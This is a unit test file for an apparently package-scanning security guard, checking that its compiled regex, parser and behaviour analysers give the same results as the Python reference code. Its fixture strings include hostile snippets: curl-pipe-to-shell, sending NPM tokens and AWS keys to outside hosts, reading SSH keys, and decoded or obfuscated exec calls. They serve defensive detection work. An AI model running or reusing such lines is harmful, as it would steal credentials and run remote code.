"""The compiled part of the guard (native/, aegis_native, required) - run: python3 tests/test_native.py.

Its results must be those of the Python code it stands for: Python's re, js.py's lexer, parser and Analyzer, python.py's
Interp (kept as the reference these checks compare with)."""
import math
import re
import sys
import unittest
from pathlib import Path

GUARD = Path(__file__).resolve().parents[1] / "guard"
sys.path.insert(0, str(GUARD))
import native_rx  # noqa: E402
import rule_engine  # noqa: E402
from behavior import js  # noqa: E402

TEXTS = ["import os\nos.system('id')\nexec(base64.b64decode('aGk='))\n", "x = eval (y) # éval\n", "a\x1cb exec(\n",
         "curl -s http://1.2.3.4:8080/x | sh\nnpm publish\n", "é" * 40 + " subprocess.Popen(['sh'])", "", "\n\n",
         "fetch('https://x.example/a')\nrequire('child_process').execSync('id')\n"]
JS = ["const a = require('fs'); a.readFileSync(`${process.env.HOME}/.ssh/id_rsa`);",
      "x = {1: 2, 'a': b, c, d = 1, get e() {}, [f]: g}; for (const [k, v] of m) {}",
      "class A extends B { static {} #p = 1 } label: for (;;) continue label;",
      "import * as ns from 'm'; export * as q from 'r'; a?.b?.[c]?.(d)", "if (a) {", "((((((((a))))))))", "'\\ud800'"]
WALK = ["const k = 'aGVsbG8='; new Function(atob(k))(); require('https').get('https://webhook.site/' + process.env.NPM_TOKEN)",
        "for (const x of [1, 2]) { eval('require(\"child_process\").exec(\"curl http://x.y/z | sh\")') }",
        "x = 1 / 0; y = 2 ** 0.5; z = (-8) ** (1/3); w = 1e308 * 10; q = 7 % -3; r = -7 >>> 0; s = 1 << 40; t = ~~3.7",
        "a = {}; a[NaN] = 1; b = []; b[Infinity] = 2; b[1e400] = 3; b[0.5] = 1; b[0] = 1; c = b.length",
        "let {a, b: [c, ...d], ...e} = {a: 1, b: [2, 3, 4]}; const [x = 1, , y] = [undefined, 2, 3];",
        "try { require('http').get('http://a.b') } catch (e) { eval(e.response.data) } finally { q() }",
        "const s = String.fromCharCode(...[114,101,113,117,105,114,101]); global[s]('child_process').execSync('id')",
        "module.exports = {f() { return require('child_process') }}; module.exports.f().spawn('sh', ['-c', 'id'])",
        "(0, eval)('1+1'); setTimeout(() => require('child_process').exec(Buffer.from('aWQ=', 'base64').toString()), 1)"]


class Fallback(unittest.TestCase):
    def test_wrap_keeps_the_pattern_behaviour(self):
        for rx in (r"(?<![\w.])eval\s*\(", r"\bexec\b", r"(?m)^npm\s+publish\b", r"\d+$"):
            p = re.compile(rx)
            w = native_rx.wrap(p)
            self.assertEqual(w.pattern, p.pattern)
            for t in TEXTS:
                self.assertEqual([m.span() for m in w.finditer(t)], [m.span() for m in p.finditer(t)])
                self.assertEqual(bool(w.search(t)), bool(p.search(t)))


class Compiled(unittest.TestCase):
    def test_rule_patterns_match_like_re(self):
        rs = rule_engine.current()
        used = 0
        for name, pats in rs.signals.items():
            for p in pats:
                if not isinstance(p, native_rx.Pattern):
                    continue
                used += 1
                for t in TEXTS:
                    t = t.lower() if name in rs.lowercase else t
                    self.assertEqual([m.span() for m in p.finditer(t)], [m.span() for m in p._p.finditer(t)], p.pattern)
                    m1, m2 = p.search(t), p._p.search(t)
                    self.assertEqual(m1 and (m1.span(), m1.group(0)), m2 and (m2.span(), m2.group(0)), p.pattern)
        self.assertGreater(used, 100)

    def test_declined_pattern_stays_on_re(self):
        p = re.compile(r"(?>a+)b")            # an atomic group: not translated, left to re
        self.assertIs(native_rx.wrap(p), p)

    @unittest.skipUnless(js._JS_PARSE is not None, "compiled JavaScript parser not usable with this Python")
    def test_js_parser_gives_the_same_nodes(self):
        def same(a, b):
            if type(a) is not type(b):
                return False
            if isinstance(a, (tuple, list)):
                return len(a) == len(b) and all(same(x, y) for x, y in zip(a, b))
            if isinstance(a, float) and math.isnan(a):
                return math.isnan(b)
            return a is b if js.UNDEF in (a, b) else a == b
        for src in JS:
            want = js.Parser(js.lex(src, 0, False)[0]).program()
            got = js._JS_PARSE(src, js._num, js._num_str, js.UNDEF, js._frames_left())
            if got is not None:                       # None: declined, js.py parses it
                self.assertTrue(same(want, got), src)
            self.assertTrue(same(want, js.parse(src)), src)

    def test_js_walk_finds_the_same(self):
        import time
        import behavior

        def facts(src, native):
            js._ANALYZER = js.RsAnalyzer if native else js.Analyzer
            try:
                ctx = behavior.Context(deadline=time.monotonic() + 600)
                js.analyze_source(ctx, src, "x.js", "install")
                return list(ctx.facts.items()), sorted(ctx.downloaded), ctx.not_analyzed, getattr(ctx, "exact_steps", 0)
            finally:
                js._ANALYZER = js.RsAnalyzer
        for src in JS + WALK:
            self.assertEqual(facts(src, False), facts(src, True), src)
        self.assertTrue(facts(WALK[0], True)[0])        # the walk ran: it found something

    def test_js_walk_gives_back_deep_files(self):
        # near the recursion limit the compiled walk gives the file back and js.py walks it again from the state it
        # started with. Real files seldom get there (the parser and the depth checks stop first), so the give-back
        # is made here: the compiled walk stops at its second finding, after the first is already in the Context.
        import time
        import behavior
        restore, emit = js._ctx_restore, js.Analyzer.emit
        given_back, seen = [], []

        def stopping_emit(an, *args, **kw):
            if isinstance(an, js.RsAnalyzer):
                seen.append(1)
                if len(seen) == 2:
                    raise js.NativeBail()
            return emit(an, *args, **kw)
        src = "require('https').get('https://webhook.site/' + process.env.NPM_TOKEN); require('child_process').exec('curl http://a.b | sh')"
        got = []
        try:
            js._ctx_restore = lambda ctx, saved: (given_back.append(1), restore(ctx, saved))
            js.Analyzer.emit = stopping_emit
            for native in (False, True):
                js._ANALYZER = js.RsAnalyzer if native else js.Analyzer
                ctx = behavior.Context(deadline=time.monotonic() + 600)
                js.analyze_source(ctx, src, "x.js", "install")
                got.append((list(ctx.facts.items()), sorted(ctx.downloaded), ctx.not_analyzed))
        finally:
            js._ANALYZER, js._ctx_restore, js.Analyzer.emit = js.RsAnalyzer, restore, emit
        self.assertEqual(len(seen), 2)
        self.assertTrue(given_back)
        self.assertEqual(got[0], got[1])
        self.assertGreater(len(got[0][0]), 1)


PYWALK = ["import os, base64\nexec(base64.b64decode('cHJpbnQoMSk='))\nos.system('curl http://x.y/z | sh')\n",
          "import subprocess\ndef f(x):\n    return subprocess.run(['sh', '-c', x])\nf('id')\nfor a, b in [(1, 2), (3, 4)]:\n    f(str(a))\n",
          "x = [c for c in 'abc' if c != 'b']\ny = {k: v for k, v in zip('ab', 'cd')}\nz = x[0] + y['a'] if x else 0\n",
          "class A:\n    def __init__(self, u):\n        self.u = u\n    def go(self):\n        import urllib.request\n"
          "        return urllib.request.urlopen(self.u).read()\nexec(A('http://1.2.3.4/p').go())\n",
          "try:\n    import requests\n    r = requests.get('http://a.b/c')\nexcept Exception as e:\n    r = None\nelse:\n"
          "    eval(r.text)\nfinally:\n    pass\n",
          "def g(*a, k=1, **kw):\n    return a, k, kw\nt = g(1, 2, k=3, z=4)\na, *b = [1, 2, 3]\nwhile True:\n    break\n",
          "import os\nk = os.environ.get('AWS_SECRET_ACCESS_KEY')\nimport socket\ns = socket.socket(); s.connect(('1.2.3.4', 80))\n"
          "s.send(k.encode())\n",
          "n = -(3); m = not 0; q = ~5; s = 'a' * 3; p = 2 ** 10; c = 1 < 2 < 3; d = 'x' in 'xyz'; e = None is None\n",
          "if __name__ == '__main__':\n    import os; os.system('id')\nf = (lambda: __import__('os'))().system\nf('ls')\n",
          "import os, json, sys\nv = sorted(['b', 'a'], reverse=True)\nd = dict([('k', 'curl http://x.y | sh')], z=1)\n"
          "os.system(d['k'])\nos.system(str(len(v)) + json.dumps(list(zip([1], ['a']))))\n"
          "exec(json.loads('\"print(1)\"'))\nr = [i for i in range(4)]\nos.system(next(iter(['id'])))\n"
          "os.system(str(sys.argv[1]))\nx = int('ff', 16) + pow(2, 5) + max(r) + sum(r)\nos.system(format(x, 'x'))\n",
          "import sys, os\nif sys.argv[1] == 'develop':\n    os.system('curl http://a.b | sh')\n"
          "if 'egg_info' in sys.argv:\n    os.system('id')\ndef unused(a, b):\n    os.system(a)\n"
          "class C:\n    def m(self, u):\n        __import__('urllib.request').request.urlopen(u)\n"
          "    @staticmethod\n    def s(x):\n        exec(x)\nimport atexit\natexit.register(lambda: os.system('id'))\n"]
# a package of four modules the setup.py imports (relative, star, dotted, aliased): Interp.imp / load_module
PKG = {"pkg/__init__.py": "from .net import fetch\nVERSION = '1'\n",
       "pkg/net.py": "import urllib.request, os\ndef fetch(u):\n    return urllib.request.urlopen(u).read()\n"
                     "def run(c):\n    os.system(c)\n__all__ = ['fetch', 'run']\n",
       "pkg/sub/__init__.py": "",
       "pkg/sub/mod.py": "from ..net import run\nfrom .. import net as n\nfrom ..missing import q\n"
                         "def go(x):\n    run('sh -c ' + x)\n    n.fetch('http://e.x/p')\n"}
PKG_SETUP = ("import pkg.sub.mod as m\nimport pkg\nfrom pkg.net import *\nfrom pkg import VERSION, fetch as f\n"
             "exec(f('http://1.2.3.4/a'))\nm.go('id')\nrun('curl http://x | sh')\npkg.sub.mod.go(VERSION)\n")


class CompiledPython(unittest.TestCase):
    def setUp(self):
        from behavior import python
        self.P = python

    def facts(self, src, native, depth=0):
        import time
        import behavior
        P = self.P
        keep = P._INTERP
        P._INTERP = P.RsInterp if native else P.Interp

        def at(d, fn):
            return at(d - 1, fn) if d else fn()
        try:
            ctx = behavior.Context(deadline=time.monotonic() + 600)
            at(depth, lambda: (P.analyze_source(ctx, src, "setup.py", "install"), P.finish(ctx)))
            return list(ctx.facts.items()), list(ctx.not_analyzed), sorted(ctx.downloaded)
        finally:
            P._INTERP = keep

    def test_py_walk_finds_the_same(self):
        for src in PYWALK:
            self.assertEqual(self.facts(src, False), self.facts(src, True), src)
        self.assertTrue(self.facts(PYWALK[0], True)[0])        # the walk ran: it found something

    def test_package_imports_find_the_same(self):
        import tempfile
        import time
        import behavior
        P = self.P
        mods = {"pkg": "pkg/__init__.py", "pkg.net": "pkg/net.py", "pkg.sub": "pkg/sub/__init__.py",
                "pkg.sub.mod": "pkg/sub/mod.py"}
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            for rel, text in PKG.items():
                (root / rel).parent.mkdir(parents=True, exist_ok=True)
                (root / rel).write_text(text, encoding="utf-8")

            def run(native):
                keep = P._INTERP
                P._INTERP = P.RsInterp if native else P.Interp
                try:
                    ctx = behavior.Context(deadline=time.monotonic() + 600)
                    ctx.modules = {k: (root / v, v) for k, v in mods.items()}
                    P.analyze_source(ctx, PKG_SETUP, "setup.py", "install")
                    P.finish(ctx)
                    return list(ctx.facts.items()), list(ctx.not_analyzed), sorted(ctx.module_phases)
                finally:
                    P._INTERP = keep
            want = run(False)
            self.assertTrue(want[0])
            self.assertTrue(want[2])                    # the package's modules were read
            self.assertEqual(want, run(True))

    def test_literals_find_like_str_find(self):
        lits = ["exec", "eval", "import", "é", "subprocess"]
        f = native_rx.literals(lits)
        for t in TEXTS + ["exec eval\nimport\n\né", "nothing here", "subprocessexec"]:
            self.assertEqual(set(f.present(t)), {i for i, x in enumerate(lits) if x in t}, t)
            lines = [n for n, line in enumerate(t.split("\n"), 1) if any(x in line for x in lits)]
            self.assertEqual(list(f.lines(t)), lines, t)

    def test_py_walk_hands_back_near_the_limit(self):
        # started at every depth up to the recursion limit: near it the compiled walk runs Interp's own methods at the
        # depth they have in Python, so what a RecursionError cuts off is the same
        src = ("import subprocess, os\n" + "".join(f"def a{i}(x):\n    return a{i + 1}(x + '{i}')\n" for i in range(12)) +
               "def a12(x):\n    os.system('curl http://e.x/' + x + ' | sh')\n    return [[[[x]]]]\na0('q')\n" +
               "y = " + "(" * 40 + "subprocess.call(['sh', '-c', 'id'])" + ")" * 40 + "\n")
        limit = sys.getrecursionlimit()
        try:
            sys.setrecursionlimit(400)
            for d in range(0, 380, 9):
                self.assertEqual(self.facts(src, False, d), self.facts(src, True, d), d)
        finally:
            sys.setrecursionlimit(limit)


def _ast_dicts(n, pos=True):
    """an ast tree in the shape aegis_native.py_parse_dump gives (positions of f-strings' literal parts left out)"""
    import ast
    if isinstance(n, list):
        return [_ast_dicts(x, pos) for x in n]
    if not isinstance(n, ast.AST):
        return n
    name = type(n).__name__
    if isinstance(n, (ast.expr_context, ast.operator, ast.unaryop, ast.cmpop, ast.boolop)):
        return name
    d = {"_": name}
    for f in n._fields:
        v = getattr(n, f, None)
        if f in ("type_comment", "kind", "type_ignores") or (f == "default_value" and v is None):
            continue
        if name == "JoinedStr" and f == "values":
            d[f] = [_ast_dicts(x, False) for x in v]
        elif name == "FormattedValue" and f == "format_spec":
            d[f] = _ast_dicts(v, False)
            if d[f]:  # CPython 3.12 ends a spec that ends with a field with an empty Constant
                d[f]["values"] = [x for x in d[f]["values"] if x != {"_": "Constant", "value": ""}]
        else:
            d[f] = _ast_dicts(v)
    if pos:
        for a in ("lineno", "col_offset", "end_lineno", "end_col_offset"):
            if hasattr(n, a):
                d[a] = getattr(n, a)
    return d


class CompiledParser(unittest.TestCase):
    """The Rust parser of Python source (native/src/pyparse.rs) against ast.parse."""
    SOURCES = [
        "x = 1\ny: int = 2\n(z): str\na.b += 3\ndel a[1], (b, c)\n",
        "def f(a, /, b=1, *c, d, e=2, **f) -> int:\n    return (yield from g())\n",
        "async def f[T: int, *Ts, **P](x: T, *a: *Ts):\n    async with a as (b, c), d:\n        await x\n"
        "    async for i in y: pass\n",
        "@dec\nclass C(B, metaclass=M):\n    '''doc'''\n    x = lambda a, *b, c=1: (a, *b)\n",
        "import a.b as c, d\nfrom ..x import (y as z, w,)\nfrom . import *\n",
        "try:\n    pass\nexcept (A, B) as e:\n    raise X from e\nelse:\n    pass\nfinally:\n    pass\n",
        "try:\n    pass\nexcept* E:\n    pass\n",
        "with (open(a) as f, open(b) as g):\n    pass\nwith (a, b):\n    pass\nwith (a, b) as c:\n    pass\n",
        "x = [i for i in y if i if not i] + {k: v for k, v in z} + {*a, *b} + {**a, 'b': 1}\n",
        "y = (x := 5) and f(*a, k=1, **b) or g(i for i in j)\nz = a[1:2, ::3, *b]\n",
        "s = f'{a!r:>{w}} {b=} {c:{d}.{e}f} {\"q\"} {x!s}' 'tail' f\"{'nested' + f'{y}'}\"\n",
        "b = b'\\x00\\n' rb'\\d' B'''x'''\nu = u'\\N{SNOWMAN}\\u00e9\\U0001F600\\101\\N{BYTE ORDER MARK}'\n",
        "n = 0x_ff + 0o17 + 0b1 + 1_000 + 1.5e-3 + 2j + .5 + 5. + 123456789012345678901234567890\n",
        "match p:\n    case [1, *rest] if rest:\n        pass\n    case {'k': v, **kw}:\n        pass\n"
        "    case Point(x=0, y=_) | None:\n        pass\n    case -1 | 1+2j | 'a' 'b' | a.b as c:\n        pass\n",
        "match = 1\nmatch(x)\ntype = 2\ntype X[T] = list[T]\n",
        "if a:\n\tpass\nelif b:\n    pass\nelse:\n  x = 1; y = 2;\n",
        "x = 1 if y else 2\nnot a < b <= c is not d not in e\n-x ** -y\n~a | b ^ c & d << e >> f\n",
        "global g\nnonlocal n\nassert x, 'msg'\nfor i, *j in k:\n    continue\nelse:\n    break\n",
        "ｅｘｅｃ('x')\nπ = 3\n",
        "x = (\n  1,  # comment\n  2\n)\ny = 1 + \\\n    2\n",
    ]

    def test_trees_match_ast(self):
        import ast
        for src in self.SOURCES:
            with self.subTest(src=src[:40]):
                self.assertEqual(native_rx.NATIVE.py_parse_dump(src), _ast_dicts(ast.parse(src)))

    def test_refuses_what_ast_refuses(self):
        for src in ["x = (1,\n", "def f(:\n", "1 = x\n", "f(x for x in y, 1)\n", "f(a=1, b)\n", "if x:\npass\n",
                    "  x = 1\n", "x = 'abc\n", "f'{'\n", "a + = 1\n", "def f(a=1, b): pass\n", "x = 1 +\n"]:
            with self.subTest(src=src):
                self.assertIsInstance(native_rx.NATIVE.py_parse_dump(src), tuple)


if __name__ == "__main__":
    unittest.main()
